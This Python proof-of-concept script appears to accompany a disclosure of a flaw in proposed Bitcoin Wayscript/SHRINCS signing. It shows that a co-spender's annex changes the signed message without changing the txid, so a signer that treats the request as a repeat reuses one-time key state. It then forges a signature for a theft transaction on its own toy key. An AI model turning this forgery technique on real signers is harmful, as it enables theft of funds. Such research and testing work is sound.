#!/usr/bin/env python3
"""Same transaction, same input, different Wayscript message: a co-spender's annex
changes what a SHRINCS key signs, so "signing the same transaction again" on the
same state counter is one-time-key reuse.

Part 1 builds the signature message of bip-wayscript.md (pin 411ae094, L225-282) for a
two-input transaction and shows that the txid does not change when the annex of
the OTHER P2MR input changes, while the message m of the victim's input does.
Part 2 signs those messages with the pinned SHRINCS reference (BIP363 pin 19e39029,
ctx = "bitcoin0", key type 0x40) on one state counter, as a signer would that
treats the request as a repeat.
Part 3 computes, from the signatures alone, how much work a forgery on a new
message costs after k such signatures, and carries one forgery out.

Usage: python3 -I annex_resign_state_reuse.py /path/to/bip-0363/impl/shrincs.py [max_k]
"""
import hashlib, importlib.util, struct, sys, time

spec = importlib.util.spec_from_file_location("shrincs", sys.argv[1])
S = importlib.util.module_from_spec(spec); spec.loader.exec_module(S)
MAX_K = int(sys.argv[2]) if len(sys.argv) > 2 else 8
CTX = b"bitcoin0"                                   # bip-wayscript.md L191

def sha(b): return hashlib.sha256(b).digest()
def tagged(tag, msg):
    t = sha(tag.encode()); return sha(t + t + msg)
def cs(n):                                          # CompactSize
    return bytes([n]) if n < 253 else b"\xfd" + struct.pack("<H", n)
def ser(b): return cs(len(b)) + b

# ---------------------------------------------------------------- a toy transaction
class In:
    def __init__(self, txid, vout, amount, spk, seq=0xfffffffd, annex=None):
        self.outpoint = txid + struct.pack("<I", vout); self.amount = amount
        self.spk = spk; self.seq = seq; self.annex = annex
class Tx:
    def __init__(self, ins, outs, version=2, locktime=0):
        self.ins, self.outs, self.version, self.locktime = ins, outs, version, locktime
    def txid(self):                                 # witness data is not part of it
        b = struct.pack("<i", self.version) + cs(len(self.ins))
        for i in self.ins: b += i.outpoint + b"\x00" + struct.pack("<I", i.seq)
        b += cs(len(self.outs))
        for v, spk in self.outs: b += struct.pack("<q", v) + ser(spk)
        b += struct.pack("<I", self.locktime)
        return sha(sha(b))[::-1].hex()

def wayscript_message(tx, idx, hash_type, tapleaf_hash, merkle_path, pubkey, codesep=0xffffffff):
    """m = hash_TapSighash(0x01 || msg), fields in the order of bip-wayscript.md L243-282."""
    acp, out = hash_type & 0x80, hash_type & 3
    msg = bytes([hash_type]) + struct.pack("<i", tx.version) + struct.pack("<I", tx.locktime)
    if not acp:
        msg += sha(b"".join(i.outpoint for i in tx.ins))
        msg += sha(b"".join(struct.pack("<q", i.amount) for i in tx.ins))
        msg += sha(b"".join(ser(i.spk) for i in tx.ins))
        msg += sha(b"".join(struct.pack("<I", i.seq) for i in tx.ins))
        # sha_annexes (L253-258): every input in order; all inputs here spend P2MR outputs
        msg += sha(b"".join(ser(i.annex if i.annex is not None else b"") for i in tx.ins))
    if out not in (2, 3):
        msg += sha(b"".join(struct.pack("<q", v) + ser(spk) for v, spk in tx.outs))
    me = tx.ins[idx]
    msg += bytes([2 + (1 if me.annex is not None else 0)])
    if acp:
        msg += me.outpoint + struct.pack("<q", me.amount) + ser(me.spk) + struct.pack("<I", me.seq)
        if me.annex is not None: msg += sha(ser(me.annex))
    else:
        msg += struct.pack("<I", idx)
    if out == 3:
        v, spk = tx.outs[idx]; msg += sha(struct.pack("<q", v) + ser(spk))
    msg += tagged("TapLeafPath", tapleaf_hash + merkle_path)
    msg += pubkey + struct.pack("<I", codesep)
    return tagged("TapSighash", b"\x01" + msg)

def p2mr_single_leaf(script):                       # bip-waystone.md L72, m = 0
    k0 = tagged("TapLeaf", bytes([0xc2]) + ser(script))
    return k0, bytes([0x52, 0x20]) + k0

# ---------------------------------------------------------------- keys and outputs
t0 = time.time()
seed = hashlib.shake_256(b"m3-8/victim seed").digest(48)
sk, pk = S.shrincs_keygen(seed, bytes([S.FXMSS_SHAPE_UNBALANCED, 3]))
print("SHRINCS key generated (%.0fs); public key %s" % (time.time() - t0, pk.hex()))
victim_pubkey = bytes([0x40]) + pk                   # key type 0x40, SHRINCS alone
victim_script = bytes([len(victim_pubkey)]) + victim_pubkey + b"\xac"      # <pubkey> OP_CHECKSIG
victim_leaf, victim_spk = p2mr_single_leaf(victim_script)
other_leaf, other_spk = p2mr_single_leaf(b"\x51")    # the co-spender's own P2MR output
payee_spk = bytes([0x52, 0x20]) + sha(b"m3-8/agreed payee")

def joint_tx(other_annex):
    return Tx([In(sha(b"m3-8/utxo A"), 0, 100_000, victim_spk),
               In(sha(b"m3-8/utxo B"), 1, 50_000, other_spk, annex=other_annex)],
              [(149_000, payee_spk)])

# ---------------------------------------------------------------- part 1
print("\nPart 1: one unsigned transaction, several messages")
annexes = [None] + [b"\x50" + bytes([j]) * j for j in range(MAX_K - 1)]   # co-spender's choices
msgs = []
for a in annexes:
    tx = joint_tx(a)
    m = wayscript_message(tx, 0, 0x01, victim_leaf, b"", victim_pubkey)
    msgs.append(m)
    print("  other input's annex %-18s txid %s...  message m %s..." % ("(none)" if a is None else a.hex(), tx.txid()[:16], m.hex()[:16]))
assert len({joint_tx(a).txid() for a in annexes}) == 1 and len(set(msgs)) == len(msgs)
print("  txids equal: True; messages all different: True")

# ---------------------------------------------------------------- part 2
print("\nPart 2: the signer treats each request as a repeat and stays on state counter 0")
sigs = [S.shrincs_sign(m, CTX, sk, 0, None) for m in msgs]
assert all(S.shrincs_verify(m, s, CTX, pk) for m, s in zip(msgs, sigs))
again = S.shrincs_sign(msgs[0], CTX, sk, 0, None)
print("  identical request -> identical signature (the case the Wayscript footnote describes):", again == sigs[0])
print("  all %d signatures verify; distinct signatures: %d; same leaf (indicator %d, index bytes %s): %s"
      % (len(sigs), len(set(sigs)), sigs[0][0], sigs[0][17:18].hex(), len({s[0:1] + s[17:18] for s in sigs}) == 1))

leaf_height = sigs[0][0]
leaf_depth = S.FXMSS_HEIGHT - leaf_height
isz = S.ceildiv(min(leaf_depth, S.FXMSS_INDEX_BITS), 8)
leaf_index = S.from_bytes(sigs[0][17:17 + isz])
pk_seed, sl_root, sf_root = pk[0:16], pk[16:32], pk[32:48]
NCH, W = S.WOTS_C_CHAIN_COUNT, 2 ** S.WOTS_C_CHAIN_BITS

def parse(sig, m):
    R = sig[1:17]; fx = sig[17 + isz:]
    bound = S.to_bytes(0, 1) + S.to_bytes(len(CTX), 1) + CTX + sl_root + m
    digest = S.H_msg_sf(R, pk_seed, sf_root, leaf_height, leaf_index, bound)
    idx = S.wots_c_map_digest(pk_seed, digest, leaf_height, leaf_index, S.from_bytes(fx[0:2]))
    chains = [fx[2 + 16 * i: 18 + 16 * i] for i in range(NCH)]
    return idx, chains, fx[2 + S.WOTS_C_CHAINS_SIZE:]
parsed = [parse(s, m) for s, m in zip(sigs, msgs)]

# ---------------------------------------------------------------- part 3
def count_sets(lo):
    """Number of index sets with lo[i] <= J[i] <= 15 and sum = WOTS_C_CONSTANT_SUM."""
    ways = {0: 1}
    for l in lo:
        nxt = {}
        for s, c in ways.items():
            for v in range(l, W):
                nxt[s + v] = nxt.get(s + v, 0) + c
        ways = nxt
    return ways.get(S.WOTS_C_CONSTANT_SUM, 0)

print("\nPart 3: what the signatures on one leaf give a forger (computed from public data)")
total = W ** NCH
print("  k signatures | lowest revealed index per chain (sum) | expected grind evaluations for a forgery")
work = {}
for k in range(1, len(parsed) + 1):
    lo = [min(p[0][i] for p in parsed[:k]) for i in range(NCH)]
    n = count_sets(lo)
    work[k] = total / n
    print("  %12d | %38d | 2^%.1f" % (k, sum(lo), __import__("math").log2(total / n)))

# carry out a forgery with the smallest k whose expected work is below 2^21 evaluations
k_use = next((k for k in sorted(work) if work[k] < 2 ** 21), None)
if k_use is None:
    print("  no k up to %d is cheap enough for this pure-Python run; the table above is the result" % len(parsed)); sys.exit(0)
lo = [min(p[0][i] for p in parsed[:k_use]) for i in range(NCH)]
donor = [min(range(k_use), key=lambda j: parsed[j][0][i]) for i in range(NCH)]
# the forger's own transaction: spends the victim's output alone, to the forger
theft = Tx([In(sha(b"m3-8/utxo A"), 0, 100_000, victim_spk)], [(99_000, bytes([0x52, 0x20]) + sha(b"m3-8/forger"))])
m_star = wayscript_message(theft, 0, 0x01, victim_leaf, b"", victim_pubkey)
assert m_star not in msgs
bound = S.to_bytes(0, 1) + S.to_bytes(len(CTX), 1) + CTX + sl_root + m_star
t0 = time.time(); tries = 0; found = None; r = 0
while found is None:
    R = hashlib.shake_256(b"m3-8/forger R %d" % r).digest(16); r += 1
    digest = S.H_msg_sf(R, pk_seed, sf_root, leaf_height, leaf_index, bound)
    for c in range(2 ** 16):
        tries += 1
        idx = S.wots_c_map_digest(pk_seed, digest, leaf_height, leaf_index, c)
        if idx is not None and all(idx[i] >= lo[i] for i in range(NCH)):
            found = (R, c, idx); break
R, c, idx = found
chains = [S.wots_c_chain_iter(parsed[donor[i]][1][i], lo[i], idx[i], pk_seed, leaf_height, leaf_index, i) for i in range(NCH)]
forged = (S.to_bytes(leaf_height, 1) + R + S.to_bytes(leaf_index, isz) + S.to_bytes(c, 2) + b"".join(chains) + parsed[0][2])
print("\n  forgery from the first %d signatures, no secret key used: %d grind evaluations, %.0fs" % (k_use, tries, time.time() - t0))
print("  forged message is for another transaction (txid %s..., pays the forger)" % theft.txid()[:16])
print("  shrincs_verify(m*, forged, 'bitcoin0', pk) with the pinned reference:", S.shrincs_verify(m_star, forged, CTX, pk))
print("  forged signature equals a signature the signer made:", forged in sigs)
